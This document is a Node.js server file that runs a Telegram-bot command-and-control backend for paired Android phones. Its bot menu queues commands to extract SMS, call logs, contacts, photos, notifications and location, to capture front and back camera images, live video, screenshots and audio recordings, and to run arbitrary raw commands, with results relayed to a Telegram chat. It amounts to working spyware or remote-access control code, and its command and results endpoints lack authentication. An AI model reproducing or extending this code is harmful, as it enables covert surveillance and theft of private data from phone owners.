// backend/server.js
const express = require('express');
const cors = require('cors');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
app.use(cors());
app.use(express.json({ limit: '50mb' }));

const PORT = process.env.PORT || 10000;
const BOT_TOKEN = process.env.BOT_TOKEN;
const RENDER_URL = process.env.RENDER_EXTERNAL_URL || 'https://phoneadmin2.onrender.com';

// ================== STATE ==================
const devices = new Map();
const commands = new Map();
const results = new Map();

let bot = null;
let botReady = false;

// ================== HELPERS ==================
function now() {
  return Date.now();
}

function makeToken() {
  return 'tok_' + Math.random().toString(36).slice(2) + now().toString(36);
}

function findDeviceByToken(token) {
  if (!token) return null;
  for (const d of devices.values()) {
    if (d.token === token) return d;
  }
  return null;
}

// ================== HEALTH ==================
app.get('/health', (req, res) => {
  res.status(200).json({
    ok: true,
    bot: botReady ? 'running' : 'starting',
    devices: devices.size,
    ts: now()
  });
});

app.get('/', (req, res) => {
  res.json({ ok: true, service: 'PhoneAdmin2', ts: now() });
});

// ================== PAIR ==================
app.post('/api/pair', (req, res) => {
  try {
    const { model, android, deviceId } = req.body || {};
    const id = deviceId && String(deviceId).trim()
      ? String(deviceId).trim()
      : 'dev_' + now() + '_' + Math.random().toString(36).slice(2, 8);
    const token = makeToken();

    const existing = devices.get(id);
    devices.set(id, {
      deviceId: id,
      model: model || 'unknown',
      android: android || 'unknown',
      token,
      lastSeen: now(),
      online: true,
      createdAt: existing ? existing.createdAt : now()
    });

    console.log(`Pairing: ${id} ${model || ''} ${android || ''}`);
    res.json({ ok: true, deviceId: id, token });
  } catch (e) {
    res.status(500).json({ ok: false, error: e.message });
  }
});

// ================== POLL ==================
app.get('/api/poll', (req, res) => {
  const auth = req.headers['authorization'] || '';
  const token = auth.replace(/^Bearer\s+/i, '').trim();
  const dev = findDeviceByToken(token);

  if (!dev) {
    return res.status(401).json({ ok: false, error: 'unauthorized' });
  }

  dev.lastSeen = now();
  dev.online = true;

  const queue = commands.get(dev.deviceId) || [];
  const next = queue.shift() || null;
  if (queue.length) commands.set(dev.deviceId, queue);
  else commands.delete(dev.deviceId);

  if (!next) {
    return res.json({ ok: true, command: '' });
  }
  res.json({
    ok: true,
    command: next.command,
    args: next.args || {},
    chatId: next.chatId || null
  });
});

// ================== REPORT ==================
app.post('/api/report', (req, res) => {
  try {
    const { token, result, chatId } = req.body || {};
    const dev = findDeviceByToken(token);
    if (!dev) {
      return res.status(401).json({ ok: false, error: 'unauthorized' });
    }
    dev.lastSeen = now();

    const text = String(result || '');
    const list = results.get(dev.deviceId) || [];
    list.push({ result: text, createdAt: now() });
    if (list.length > 100) list.shift();
    results.set(dev.deviceId, list);

    if (bot && botReady && chatId) {
      const preview = text.length > 3500 ? text.slice(0, 3500) + '\n...[qisqartirildi]' : text;
      const label = `📱 ${dev.deviceId} (${dev.model})\n──────────\n${preview}`;
      bot.sendMessage(chatId, label).catch((e) => {
        console.error('Botga yuborish xato:', e.message);
      });
    }

    res.json({ ok: true });
  } catch (e) {
    res.status(500).json({ ok: false, error: e.message });
  }
});

// ================== DEVICE LIST ==================
app.get('/api/devices', (req, res) => {
  const list = [];
  for (const d of devices.values()) {
    list.push({
      deviceId: d.deviceId,
      model: d.model,
      android: d.android,
      online: d.online && (now() - d.lastSeen < 120000),
      lastSeen: d.lastSeen
    });
  }
  res.json({ ok: true, devices: list });
});

// ================== SEND COMMAND ==================
app.post('/api/command', (req, res) => {
  try {
    const { deviceId, command, args, chatId } = req.body || {};
    const dev = devices.get(String(deviceId));
    if (!dev) {
      return res.status(404).json({ ok: false, error: 'device not found' });
    }
    const queue = commands.get(dev.deviceId) || [];
    queue.push({
      command: String(command || ''),
      args: args || {},
      chatId: chatId || null,
      createdAt: now()
    });
    commands.set(dev.deviceId, queue);
    res.json({ ok: true, queued: queue.length });
  } catch (e) {
    res.status(500).json({ ok: false, error: e.message });
  }
});

app.get('/api/results/:deviceId', (req, res) => {
  const id = req.params.deviceId;
  res.json({ ok: true, results: results.get(id) || [] });
});

// ================== BOT ==================
function registerHandlers(b) {
  const mainMenu = {
    inline_keyboard: [
      [
        { text: '📱 Qurilmalar', callback_data: 'menu:devices' },
        { text: '🔄 Yangilash', callback_data: 'menu:refresh' }
      ]
    ]
  };

  const deviceKeyboard = (list) => {
    const rows = list.slice(0, 8).map(d => ([{
      text: `${d.model} ${now() - d.lastSeen < 120000 ? '🟢' : '⚪'} (${d.deviceId.slice(-6)})`,
      callback_data: `sel:${d.deviceId}`
    }]));
    rows.push([{ text: '⬅️ Orqaga', callback_data: 'menu:main' }]);
    return { inline_keyboard: rows };
  };

  const commandKeyboard = (deviceId) => ({
    inline_keyboard: [
      [
        { text: '⚡ Holat', callback_data: `run:${deviceId}:status` },
        { text: '🔋 Batareya', callback_data: `run:${deviceId}:battery` }
      ],
      [
        { text: '💾 Xotira', callback_data: `run:${deviceId}:storage` },
        { text: '🌐 Tarmoq', callback_data: `run:${deviceId}:network` }
      ],
      [
        { text: '📶 Wi-Fi', callback_data: `run:${deviceId}:wifi` },
        { text: '📋 Ilovalar', callback_data: `run:${deviceId}:apps` }
      ],
      [
        { text: '📊 Faollik', callback_data: `run:${deviceId}:activity` },
        { text: '📍 Joylashuv', callback_data: `run:${deviceId}:location` }
      ],
      [
        { text: '📞 Qo\'ng\'iroqlar', callback_data: `run:${deviceId}:calls` },
        { text: '✉️ SMS', callback_data: `run:${deviceId}:sms` }
      ],
      [
        { text: '👥 Kontaktlar', callback_data: `run:${deviceId}:contacts` },
        { text: '🖼 Rasmlar', callback_data: `run:${deviceId}:photos` }
      ],
      [
        { text: '🎬 Videolar', callback_data: `run:${deviceId}:videos` },
        { text: '🔔 Bildirishnoma', callback_data: `run:${deviceId}:notifications` }
      ],
      [
        { text: '📷 Old kamera', callback_data: `run:${deviceId}:frontcam` },
        { text: '📸 Orqa kamera', callback_data: `run:${deviceId}:backcam` }
      ],
      [
        { text: '🎥 Video oqim', callback_data: `run:${deviceId}:livevideo` },
        { text: '🖼 Skrinshot', callback_data: `run:${deviceId}:screenshot` }
      ],
      [
        { text: '🎙 Ovoz yozish', callback_data: `run:${deviceId}:record` },
        { text: '⏹ To\'xtatish', callback_data: `run:${deviceId}:stop_record` }
      ],
      [
        { text: '⬅️ Qurilmalar', callback_data: 'menu:devices' }
      ]
    ]
  });

  const sendMain = (chatId) => {
    b.sendMessage(chatId, '📱 PhoneAdmin menyu:', { reply_markup: mainMenu });
  };

  b.onText(/\/start|\/menu/, (msg) => {
    sendMain(msg.chat.id);
  });

  b.onText(/\/devices/, (msg) => {
    const list = Array.from(devices.values());
    if (!list.length) {
      return b.sendMessage(msg.chat.id, 'Hozircha qurilma ulanmagan.');
    }
    b.sendMessage(msg.chat.id, 'Qurilmani tanlang:', { reply_markup: deviceKeyboard(list) });
  });

  b.onText(/^\/cmd\s+(\S+)\s+(\S+)(?:\s+(.*))?$/, (msg, match) => {
    const deviceId = match[1];
    const command = match[2];
    const raw = match[3] || '';
    const args = raw ? { raw } : {};
    const dev = devices.get(deviceId);
    if (!dev) {
      return b.sendMessage(msg.chat.id, 'Qurilma topilmadi: ' + deviceId);
    }
    const queue = commands.get(deviceId) || [];
    queue.push({ command, args, chatId: msg.chat.id, createdAt: now() });
    commands.set(deviceId, queue);
    b.sendMessage(msg.chat.id, `⏳ Navbatga qo'yildi: /${command} → ${deviceId}`);
  });

  b.onText(/^\/raw\s+(\S+)\s+(.+)$/, (msg, match) => {
    const deviceId = match[1];
    const raw = match[2];
    const dev = devices.get(deviceId);
    if (!dev) {
      return b.sendMessage(msg.chat.id, 'Qurilma topilmadi: ' + deviceId);
    }
    const queue = commands.get(deviceId) || [];
    queue.push({ command: 'raw', args: { raw }, chatId: msg.chat.id, createdAt: now() });
    commands.set(deviceId, queue);
    b.sendMessage(msg.chat.id, `⏳ Raw buyruq navbatga qo'yildi → ${deviceId}`);
  });

  b.on('callback_query', (query) => {
    const data = query.data || '';
    const chatId = query.message.chat.id;
    b.answerCallbackQuery(query.id).catch(() => {});

    if (data === 'menu:main' || data === 'menu:refresh') {
      const list = Array.from(devices.values());
      const text = list.length
        ? `Qurilmalar (${list.length}):`
        : 'Qurilmalar yo\'q. APK\'da Pair bosing.';
      return b.sendMessage(chatId, text, {
        reply_markup: list.length ? deviceKeyboard(list) : mainMenu
      });
    }

    if (data === 'menu:devices') {
      const list = Array.from(devices.values());
      if (!list.length) {
        return b.sendMessage(chatId, 'Hozircha qurilma ulanmagan.');
      }
      return b.sendMessage(chatId, 'Qurilmani tanlang:', { reply_markup: deviceKeyboard(list) });
    }

    if (data.startsWith('sel:')) {
      const deviceId = data.slice(4);
      const dev = devices.get(deviceId);
      if (!dev) {
        return b.sendMessage(chatId, 'Qurilma topilmadi.');
      }
      return b.sendMessage(
        chatId,
        `📱 ${dev.deviceId}\nModel: ${dev.model}\nAndroid: ${dev.android}\nHolat: ${now() - dev.lastSeen < 120000 ? '🟢 online' : '⚪ offline'}`,
        { reply_markup: commandKeyboard(deviceId) }
      );
    }

    if (data.startsWith('run:')) {
      const parts = data.split(':');
      const deviceId = parts[1];
      const command = parts[2];
      const dev = devices.get(deviceId);
      if (!dev) {
        return b.sendMessage(chatId, 'Qurilma topilmadi.');
      }
      const queue = commands.get(deviceId) || [];
      queue.push({ command, args: {}, chatId, createdAt: now() });
      commands.set(deviceId, queue);
      return b.sendMessage(chatId, `⏳ ${command} → ${dev.model} navbatga qo'yildi`);
    }
  });

  b.on('polling_error', (err) => {
    console.error('Polling xato:', err.code || err.message);
  });

  b.on('error', (err) => {
    console.error('Bot xato:', err.code || err.message);
  });
}

async function startBot() {
  if (!BOT_TOKEN) {
    console.error('BOT_TOKEN env yo\'q');
    return;
  }

  while (true) {
    try {
      console.log('Bot ishga tushmoqda...');
      bot = new TelegramBot(BOT_TOKEN, {
        polling: {
          interval: 2000,
          autoStart: true,
          params: { timeout: 30 }
        },
        request: { timeout: 45000 }
      });

      const me = await bot.getMe();
      console.log('Bot tayyor:', me.username);
      botReady = true;

      registerHandlers(bot);
      await new Promise(() => {});
    } catch (err) {
      botReady = false;
      console.error('Bot start xato:', err.code || err.message);
      if (bot) {
        try { await bot.stopPolling(); } catch (_) {}
        bot = null;
      }
    }
    console.log('5 soniyadan keyin qayta urinish...');
    await new Promise(r => setTimeout(r, 5000));
  }
}

// ================== KEEP-ALIVE ==================
setInterval(() => {
  const https = require('https');
  https.get(RENDER_URL + '/health', (res) => {
    console.log('Keep-alive:', res.statusCode);
  }).on('error', (e) => {
    console.error('Keep-alive xato:', e.message);
  });
}, 4 * 60 * 1000);

// ================== LISTEN ==================
app.listen(PORT, '0.0.0.0', () => {
  console.log('PhoneAdmin backend ishlayapti: ' + PORT);
  setImmediate(() => startBot());
});
